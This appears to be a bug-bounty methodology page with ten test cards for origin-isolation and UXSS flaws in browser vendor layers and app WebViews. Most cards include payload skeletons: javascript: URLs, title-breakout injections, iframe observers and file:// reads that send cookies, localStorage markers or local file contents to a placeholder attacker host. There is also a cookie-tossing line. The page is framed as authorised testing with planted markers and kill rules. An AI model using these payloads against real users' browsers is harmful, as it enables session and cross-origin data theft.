---
description: >-
  10 test cards for app-layer origin isolation: script in the top origin, native
  JS built from strings, shared storage, feature-mediated reads, WebView flags,
  request interceptors.
---

# ISO · Origin Isolation and UXSS at the App Layer

The engine enforces the same-origin policy between web origins. The **vendor layer** can still break it: native code that evaluates strings inside pages, shares cookies/storage between views of different trust, extracts page content on the user's behalf (translate, reader, summarise), or attaches credentials to requests by weak host matching. This module tests those app-layer isolation seams.

**Root cause pattern:** native code runs script or moves data across origins _outside_ the engine's SOP — built from attacker-influenced strings, shared stores, or privileged "helper" features.

**Attacker models:** `W` · `F` · `L` · `C`. **Typical programs that pay:** browser programs (UXSS / SOP bypass is a top tier — but the report must show **cross-origin data access**), app programs (shared-session leaks).

{% hint style="info" %}
**Start here.** ISO-01 (script in the current top origin through a navigation-time path), ISO-02 (native-built JS strings), ISO-08 (request interceptors that auto-attach credentials). Always prove impact with a **planted marker** on a victim origin you control — the programs ask for "access to another origin's data", not for `alert(1)`.
{% endhint %}

| ID     | Case                                                                           | Attacker | Gesture | Oracle                         | Typical program fit        |
| ------ | ------------------------------------------------------------------------------ | -------- | ------- | ------------------------------ | -------------------------- |
| ISO-01 | Script execution in the current top origin via a navigation-time path          | L, W     | G0–G2   | cross-origin read              | browser                    |
| ISO-02 | Native JS evaluation / user scripts built from attacker-influenced strings     | W, C     | G0      | execution-context beacon       | browser / app              |
| ISO-03 | Cookie/storage sharing between content tabs and privileged views               | W        | G0      | header log / cross-origin read | app                        |
| ISO-04 | Private mode, profile, container and account-switch isolation                  | W, P     | G0      | cross-origin read              | browser                    |
| ISO-05 | Feature-mediated cross-origin reads (translate, reader, summarise, OCR)        | C        | G1      | cross-origin read              | browser                    |
| ISO-06 | Saved-page and local-file origins reading other origins/files                  | W        | G1–G2   | cross-origin read              | browser / app              |
| ISO-07 | WebView configuration flags (file/universal access, mixed content, debuggable) | W        | G0      | cross-origin read              | app                        |
| ISO-08 | Request interceptors attaching cookies/auth/custom headers                     | W, N     | G0      | header log                     | app                        |
| ISO-09 | Injected content scripts exposing privileged data/functions                    | W        | G0      | cross-origin read              | app                        |
| ISO-10 | Engine patch-gap check (only where a patch-gap policy exists)                  | W        | G0      | execution-context beacon       | browser (policy-dependent) |

**Standard victim setup (use in every case):** host `https://<victim-origin>/marker` that stores `localStorage.secret='MARKER-<random>'` and sets a cookie `session=MARKER-<random>` (non-HttpOnly for the proof, HttpOnly variant where relevant). **Pass signal = the marker value reaches `<attacker-host>`.**

<details>

<summary><strong>ISO-01 — Script execution in the current top origin through a navigation-time path</strong></summary>

**Why it works:** a navigation-time feature (external link, secondary gesture, redirect, `view-source`, canonical/AMP handling) evaluates or loads a `javascript:` URL against the _currently displayed_ top document.

**Attacker / gesture:** `L`, `W` · `G0–G2` · **Class:** CWE-79 → UXSS

**Steps**

1. Open the victim marker page in the app (it must stay the _top_ document).
2. Deliver the attacker input through one path at a time: EXT-02/03 deeplink, NAV-07 secondary gestures, drag/drop, "open in new tab", canonical/AMP element, `view-source:` link, download.
3. Payload reads the marker and beacons it out.

**Payload skeleton**

```
javascript:fetch('https://<attacker-host>/log?case=ISO-01&d='+encodeURIComponent(localStorage.secret+'|'+document.cookie))
```

**Oracle:** cross-origin read — marker arrives at the listener with `origin=<victim-origin>`.

**Controls:** the same URL from the page's own link is blocked; blank-origin execution does not count.

**Differential baseline:** upstream browser with the same engine milestone.

**Kill rules:** script runs in `about:blank`/opaque origin; requires the user to type or paste; requires a changed setting.

**Impact:** UXSS/SOP bypass tier — the highest browser-program class below sandbox escape.

**Chains to:** EXT-02, NAV-07, AUTH-05 · **Prior art:** CVE-2024-26283, CVE-2024-1563, CVE-2024-26282 (AMP URL with a canonical element executed JavaScript from an opened bookmarked page), CVE-2024-31393.

</details>

<details>

<summary><strong>ISO-02 — Native JS evaluation and user scripts built from attacker-influenced strings</strong></summary>

**Why it works:** native code assembles JavaScript with string concatenation (`"setTitle('" + title + "')"`) and evaluates it in a page; a quote in the title/URL/selection breaks out of the string literal and runs attacker script in that page's origin (and often a more privileged world).

**Attacker / gesture:** `W`, `C` · `G0` · **Class:** CWE-94 / CWE-79

**Steps**

1. Find evaluation sites: strings with `evaluateJavaScript`, `loadUrl("javascript:`, `evaluateJavascript(`, template literals built from `document.title`, `location`, selected text, form values, `postMessage` data.
2. Put quote/script breakers in every attacker-controlled input those features read: page `<title>`, `<meta>`, URL fragments, selected text, form field values, link text.
3. Trigger the feature (translate banner, reader, find-in-page, autofill, share, "page info") and watch for execution.

**Payload skeleton**

```html
<title>x'+navigator.sendBeacon('https://<attacker-host>/log?case=ISO-02',location.origin)+'</title>
<p id=a>"+navigator.sendBeacon('https://<attacker-host>/log?case=ISO-02b',location.origin)+"</p>
```

Break-outs to cycle: `'`, `"`, `` ` ``, `\`, `</script>`, `${…}`, newlines, U+2028/2029, very long values.

**Oracle:** execution-context beacon (origin = the page being evaluated, or a privileged one).

**Controls:** benign titles behave normally.

**Kill rules:** values are JSON-encoded before evaluation.

**Impact:** script in the victim origin when the evaluated page is a _different_ origin (e.g. an injected content script on a cross-origin frame).

**Chains to:** BRG-08, FTR-02 · **Prior art:** CVE-2026-44698 / GHSA-7jp2-p2fw-mgvf (callback interpolated into evaluated JS).

</details>

<details>

<summary><strong>ISO-03 — Cookie and storage sharing between content tabs and privileged views</strong></summary>

**Why it works:** the same cookie store / `WKProcessPool` / `WebViewDatabase` serves normal tabs and privileged views (login, payment, mini-app, "account" pages). Content visited in a tab becomes a cookie _setter_ for the privileged view, or the privileged view's cookies are readable from tabs.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-565 / CWE-1275

**Steps**

1. Identify privileged views (account/login WebView, payment, mini-app container) and their hosts.
2. From a normal tab, set/overwrite cookies for the privileged host if scoping allows (sibling subdomain, `Domain=` attribute, cookie tossing); check `SameSite`/prefix handling.
3. Check storage partitioning: does a mini-app share storage/cookies with the browser tabs? Does `localStorage` of a trusted origin appear in an attacker-framed context?

**Payload skeleton**

```js
document.cookie = 'session=ATTACKER-<id>; Domain=.<trusted-parent-domain>; Path=/; Secure';
```

**Oracle:** header log — the privileged view's request carries the attacker's cookie (login/session fixation) or the attacker reads a victim cookie.

**Controls:** upstream browser isolates storage per top-level site.

**Kill rules:** needs a sibling subdomain you cannot control and no tossing primitive; programs exclude missing flags alone.

**Chains to:** AUTH-06, BRG-11 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>ISO-04 — Private mode, profile, container and account-switch isolation</strong></summary>

**Why it works:** private windows or secondary profiles reuse a global (network stack, favicon/thumbnail cache, service worker registry, download list, autofill store) that leaks identity or content across the boundary.

**Attacker / gesture:** `W` (cross-site tracking), `P` (local) · `G0` · **Class:** CWE-488 / CWE-359

**Steps**

1. Set a unique marker in `localStorage`, `IndexedDB`, cookies, service worker, `Cache API` in a normal tab.
2. Open a private/second-profile tab, same origin: read all stores; also compare network behaviour (connection reuse, HSTS, cached redirects, `Vary` caches).
3. Reverse direction, and after switching accounts/profiles inside the app.

**Payload skeleton**

```js
navigator.sendBeacon('https://<attacker-host>/log?case=ISO-04', JSON.stringify({ls:localStorage.getItem('m'), c:document.cookie, sw:(await navigator.serviceWorker.getRegistrations()).length}));
```

**Oracle:** cross-origin read (marker crosses the private/profile boundary).

**Controls:** upstream browser keeps the stores separate.

**Kill rules:** local-only observation (same device user) → many programs exclude `P`; HSTS/cache hints are low value.

**Chains to:** LOC-05 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>ISO-05 — Feature-mediated cross-origin reads (translate, reader, summarise, page info, screenshot/OCR)</strong></summary>

**Why it works:** the feature fetches or extracts content on behalf of the user with the _browser's_ privileges and shows it in a context an attacker can influence — e.g. a translated DOM exposing text of a cross-origin iframe, or a summary request carrying a cross-origin page's text to a server the attacker can read through shared URLs.

**Attacker / gesture:** `C`, `W` · `G1` · **Class:** CWE-200 / CWE-346

**Steps**

1. Embed the victim marker page in an iframe of your page (same-site/not same-site variants); trigger translate/reader/summarise/OCR from the UI.
2. Look for the extracted text in places your page can observe: mutated DOM (`MutationObserver`), `postMessage`, resulting URLs/history titles, `window.name`, server-side logs of your own endpoints that the feature calls (e.g. "share this summary" links).
3. Test the reverse: attacker text in an iframe crossing into the victim's translation/summary context.

**Payload skeleton**

```html
<iframe src="https://<victim-origin>/marker"></iframe>
<script>new MutationObserver(m => navigator.sendBeacon('https://<attacker-host>/log?case=ISO-05', document.documentElement.innerText.slice(0,500))).observe(document, {subtree:true,childList:true,characterData:true});</script>
```

**Oracle:** cross-origin read — marker text reaches the listener via the feature.

**Controls:** without invoking the feature the text is not observable.

**Differential baseline:** upstream feature (translate) — if the same, engine/feature issue upstream.

**Kill rules:** the feature only reads the _top_ frame's text; the user must paste the result somewhere.

**Chains to:** AIA-02, FTR-03 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>ISO-06 — Saved-page and local-file origins reading other origins or local files</strong></summary>

**Why it works:** "save page", offline copies, MHTML/webarchive and downloaded HTML run under a _file_ or _app_ origin with broader powers than the original site.

**Attacker / gesture:** `W` → `L` · `G1–G2` · **Class:** CWE-73

**Steps**

1. Save/export your page (marker content included) through the browser's own feature; open the saved copy.
2. In the saved copy run: `fetch('file:///…')`, read `localStorage`/cookies of origins the file might inherit, iframe other local files.
3. For webarchive/MHTML: craft an archive whose recorded origin claims the victim host; open it.

**Payload skeleton**

```js
fetch('file:///<marker-file>').then(r=>r.text()).then(t=>navigator.sendBeacon('https://<attacker-host>/log?case=ISO-06',t));
```

**Oracle:** cross-origin read from the saved document.

**Controls:** the original online page cannot read the file.

**Kill rules:** local file opened in an opaque origin; requires attacker write access to the user's filesystem.

**Chains to:** DLF-04, NAV-08 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>ISO-07 — WebView configuration: file and universal access flags, mixed-content mode, debuggable views</strong></summary>

**Why it works:** in-app WebViews inherit insecure defaults or developer flags: file URLs may read other files (`allowFileAccess[FromFileURLs]`, `allowUniversalAccessFromFileURLs`), mixed content may be allowed, the view may be remotely debuggable.

**Attacker / gesture:** `W`, `L` · `G0` · **Class:** CWE-200 / CWE-489

**Steps**

1. Static: decompiled app / strings for the setting names; React Native/Cordova bundles expose them as props (decompile the JS bundle — the shipped literal shows real runtime values).
2. Dynamic: load an https page that requests `file://` and `http://` subresources; test universal access; enable remote debugging checks (`WebView.setWebContentsDebuggingEnabled` / `isInspectable`) via listing debuggable sockets (`adb shell cat /proc/net/unix | grep devtools`).
3. Needs a path to load attacker content in that view (EXT-02, BRG-11).

**Payload skeleton**

```js
fetch('file:///<app-private-file>').then(r=>r.text()).then(t=>navigator.sendBeacon('https://<attacker-host>/log?case=ISO-07',t.slice(0,200)));
```

**Oracle:** cross-origin read of a local marker file.

**Controls:** an https page in the reference shell cannot read `file:`.

**Kill rules:** the flag is set but no way to load attacker content in that view; value only exists in an unused code path. A config literal alone is **not** a finding.

**Chains to:** EXT-02, NAV-08 · **Prior art:** OWASP MASTG WebView tests.

</details>

<details>

<summary><strong>ISO-08 — Request interceptors attaching cookies, authorization or custom headers by weak host match or across redirects</strong></summary>

**Why it works:** vendor apps add `Authorization`, device ids or SSO cookies to web requests for "their" domains. The host test is a suffix/contains; redirects carry the header onward; subresources and iframes get it too.

**Attacker / gesture:** `W`, `N` · `G0` · **Class:** CWE-201 / CWE-522

**Steps**

1. Listener diff (Phase 1): load your page and log _all_ request headers; then load pages on hosts that _look like_ vendor hosts (`<vendor-name>.<attacker-host>`, `<attacker-host>/<vendor-host>`, `…<vendor-host>.evil`) and via a vendor-host **redirect** to `<attacker-host>`.
2. Inspect the vendor's own embedded views: which headers appear on requests to your host after entering through a vendor URL?
3. Compare with the upstream browser (no such headers).

**Payload skeleton (listener expectation)**

```
GET /x HTTP/1.1
Host: <attacker-host>
Authorization: <should-never-appear>
X-<vendor>-Device: <should-never-appear>
```

**Oracle:** header log — credentials/identifiers arrive at a host that should not receive them.

**Controls:** an unrelated host receives no such headers.

**Differential baseline:** upstream browser and reference shell send none.

**Kill rules:** only a stable _device-id_ header (privacy lead, rarely paid); header goes only to first-party hosts after exact-match validation.

**Impact:** credential/session theft with one link — high tier if the header is an authentication secret.

**Chains to:** EXT-09, BRG-11, AUTH-06 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>ISO-09 — Injected content scripts exposing privileged data or functions to the page</strong></summary>

**Why it works:** scripts injected by the browser (translate, shopping, video, ad-block, "page tools") run in the page world and expose events, globals or DOM nodes (`CustomEvent`, `postMessage`) the page can trigger and read — sometimes carrying data from other origins or from native.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-749

**Steps**

1. Diff globals/listeners (BRG-01); list `message`/custom event names the injected code listens to or dispatches (grep function bodies for `addEventListener`, `postMessage`, `dispatchEvent`).
2. From the page dispatch those events with crafted details; capture what the injected code posts back.
3. Check frame scope (all frames vs main only).

**Payload skeleton**

```js
addEventListener('message', e => navigator.sendBeacon('https://<attacker-host>/log?case=ISO-09', JSON.stringify(e.data)));
window.postMessage({type:'<event-name-from-bodies>', payload:{}}, '*');
```

**Oracle:** native/cross-origin data in a captured message.

**Controls:** reference shell shows none.

**Kill rules:** data returned is only the page's own content.

**Chains to:** BRG-09, FTR-07 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>ISO-10 — Engine patch-gap check (only where the program has a patch-gap policy)</strong></summary>

**Why it works:** forks lag upstream; a publicly fixed engine bug stays exploitable for weeks. Some programs reward _known-fixed, still-vulnerable_ builds ("1-day" policy).

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-1104

**Steps**

1. Read the program's 1-day/patch-gap policy first. No policy → skip.
2. Record the exact engine version string of the target; compare with the upstream milestone and its published security fixes.
3. Only if the policy asks for proof: reproduce the _public_ fix's regression test in the target (no new exploit development).

**Oracle:** execution-context beacon from the public test case.

**Controls:** the fixed upstream build.

**Kill rules:** no policy; the fix is in a component the target does not ship.

**Prior art:** no public reference collected.

</details>

## Sweeps and chains

* **Sibling sweep:** every delivery path (EXT/NAV) × victim state (logged in, private) × view type (tab, in-app browser, mini-app).
* **Chains:** ISO-08 (credential headers) + EXT-09 (open redirect) = one-link credential theft; ISO-02 + FTR-02 (translate DOM) = script in a translated origin; ISO-01 → AUTH-05 (session via token exchange).
* **Regression lane:** keep the marker setup; re-run ISO-01/05/08 after every release.

## Kill rules for this module

* [ ] Script executes only in a blank/opaque origin → not UXSS.
* [ ] No planted marker proof (just `alert`) → not finished (browser programs ask for data access).
* [ ] Reproduces in the upstream browser at the same milestone → engine root cause.
* [ ] Configuration literal without a reachable load path → informational only.
* [ ] Requires local filesystem write or jailbreak/root → kill.

## References

CVE-2024-26283 · CVE-2024-1563 · CVE-2024-26282 · CVE-2024-31393 · CVE-2026-44698 / GHSA-7jp2-p2fw-mgvf · CVE-2020-6506 (Android WebView policy enforcement → site-isolation bypass, for the class) · OWASP MASTG WebView and bridge tests.
